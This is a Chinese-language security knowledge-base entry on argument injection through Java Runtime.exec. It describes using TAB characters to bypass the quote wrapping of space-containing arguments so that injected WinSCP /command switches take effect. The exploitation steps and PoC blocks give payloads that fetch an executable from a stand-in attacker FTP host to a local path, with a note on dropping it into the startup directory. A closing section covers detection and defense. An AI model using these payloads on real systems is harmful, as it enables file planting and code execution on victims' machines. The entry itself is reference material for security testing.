---
id: web-java-rce-tab-bypass-quote-winscp-command-switch-injection
title: Java Runtime.exec 命令行参数注入：空格会触发双引号包裹使开关失效，用 TAB 分隔绕过；注入 WinSCP /command 脚本实现任意文件下载
type: scenario
domain: web
path: web/java/rce
technique: runtime-exec-tab-bypass-quote-winscp-command-switch-injection
tags:
- java
- command-injection
- argument-injection
- runtime-exec
- tab
- quote-bypass
- winscp
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1536
  verified_at: '2026-12-22T15:03:38+08:00'
  notes: 已对照原文核对；空格引号包裹与 TAB 绕过、WinSCP /command 与 SCP/FTP 差异均与原文一致；示例凭据已改为占位符；无图可读，仅依据正文核对
url: /docs/web/java/rce/web-java-rce-tab-bypass-quote-winscp-command-switch-injection/
draft: false
kb_aliases:
- Runtime.exec 参数注入 TAB
- TAB 代替空格 绕过引号
- WinSCP /command 参数注入
- WinSCP 命令行 开关注入
- Java 无 shell 参数注入
- 双引号包裹 参数注入 绕过
---

## 一句话结论

Java `Runtime.exec(String)` 不经过 shell，`&&`/`>` 等元字符无效，只能做参数注入；当上层把用户输入当作"一个参数"并在含空格时用双引号包裹时，普通空格分隔的开关（`/command ...`）会被包成一个 argv 而失效；改用 TAB 作为分隔符，包裹逻辑不再触发，注入的 WinSCP 开关即可生效——利用 WinSCP `/command` 脚本（`open`/`get`/`exit`）可把远程文件下载到本地任意路径。

## 原理

- **无 shell**：Java `Runtime.exec(String)`/`ProcessBuilder` 把字符串按空白切分后直接 `execve`，没有 shell 解析，`&&`、`>`、`|` 只是普通字符/参数（原文 `ipconfig>c:\ff&&xxoo...` 命令行语法成立但不产生文件）。
- **参数注入思路**：不能注入 shell 命令，但可以控制被调用程序（WinSCP）的 argv——只要注入以空白分隔的选项/开关。
- **引号包裹**：客户端在拼 WinSCP 命令行时，对含空格的那段参数加了双引号（原文注入 `/a -b ...` 后 error.log 里参数多了一对双引号），整段被当成一个参数，开关无效。
- **TAB 绕过**：fuzz 发现用 TAB 代替空格后，程序不再加双引号（判断"含空格"的逻辑不匹配 TAB），而 TAB 仍是 argv 分隔符（Java `StringTokenizer` 默认按 ` \t\n\r\f` 切分）→ `/command`、`/log=` 等成为独立开关。
- **WinSCP /command**：WinSCP 支持 `/command "..." "..."` 逐条执行脚本命令：`option confirm off`、`open ftp://user:pass@host`、`get <remote> <local>`、`exit`；`/log=<file>` 输出日志。SCP 需 `-hostkey="ssh-rsa 2048 <指纹>"`（指纹会变），FTP 明文且无 hostkey。
- **为什么成立**：参数注入把"数据"变成"选项"，程序自身功能（脚本执行、下载文件）完成剩余利用；TAB 同时满足"绕过上层的空格引号包裹"与"被 Runtime.exec 当作分隔符"。

## 触发条件

- 用户可控输入被拼进 Java `Runtime.exec(String)` 的命令行且位于参数位置（不是程序名）。
- 上层对含空格的参数做双引号包裹（常见于把用户输入当单个参数的拼接逻辑）。
- 被调用程序存在危险的开关/脚本模式（此处为 WinSCP `/command`）。
- 有可控的远程文件源（FTP/SCP/HTTP）可下载。

## 利用步骤

1. 确认是 Runtime.exec/ProcessBuilder（无 shell）：注入 `&&`、`>` 等观察无效。
2. 尝试空格分隔的开关（如 `/a -b ...`），在日志里看到参数被双引号包住 → 无效。
3. 用 TAB 代替空格重新发送，日志显示开关成为独立参数。
4. 注入 WinSCP `/command`：`/command<TAB>"open<TAB>ftp://anonymous:anonymous@<attacker>"<TAB>"get<TAB>1.exe<TAB>C:\path\1.exe"<TAB>"exit"<TAB>/log=scp4.log`。
5. 看 `/log=` 指定日志确认执行；SCP 需 `-hostkey`（会变），FTP 最稳。
6. 文件落到本地后按需要放到启动目录/覆盖 exe。

## PoC

```text
# username 字段注入（空格全部换成 TAB）
/command	"open	ftp://anonymous:anonymous@<attacker-domain>"	"get	1.exe	C:\path\1.exe"	"exit"	/log=scp4.log	xxoo...
```

```text
# SCP 版本（需 -hostkey，指纹随机器变化，不稳定）
/command "option confirm off" "open root:<password>@<host> -hostkey=""ssh-rsa 2048 <fingerprint>""" "put c:\1.txt /tmp/winscp.txt" "exit" /log=scp4.log
```

```text
# 对照：空格分隔会被双引号包成一个参数（失效）
/a -b aanxxoo...
```

## 变体与关联

- 变体：SCP 需要 `-hostkey` 且指纹不稳定；FTP 明文无 hostkey。
- 变体：其他带脚本/命令开关的程序同样可作参数注入的目标（如 find -exec、curl -F 等）。
- 关联：[[web-java-rce-runtime-exec-string-prefix-program-command-injection]]（Runtime.exec 前缀可控）、[[web-generic-command-injection-api-shell-semantics]]（shell/非 shell 判定）、[[web-generic-command-injection-find-exec-argument-injection]]（ProcessBuilder 追加参数注入 find -exec）、[[mobile-android-runtime-exec-wget-url-argument-injection-post-file-exfil]]（Runtime.exec 空格参数注入 wget）、[[web-generic-csrf-cloud-pc-client-localhost-jsonp-winscp-command-injection]]（该注入在云 PC 客户端本地接口上的完整链）。
- 边界：上层若按任意空白字符判断并统一加引号，或对参数做转义/白名单，则 TAB 绕过失效；无危险开关的程序不成立。

## 检测与防御

- 防御：不要用字符串拼接命令行；用 ProcessBuilder 参数数组并对每个参数做白名单/校验；对用户输入中的空白、引号、`/` 开关前缀做过滤；限制被调用程序的开关（如 WinSCP 用固定模板、禁用 /command）。
- 检测：日志中出现 TAB、`/command`、`/log=`、`open ftp://` 等异常参数；进程创建链中 WinSCP 的命令行含未知开关；异常文件写入启动目录。
- 加固：以"参数数组"方式调用外部程序，避免任何用户输入进入选项位置。
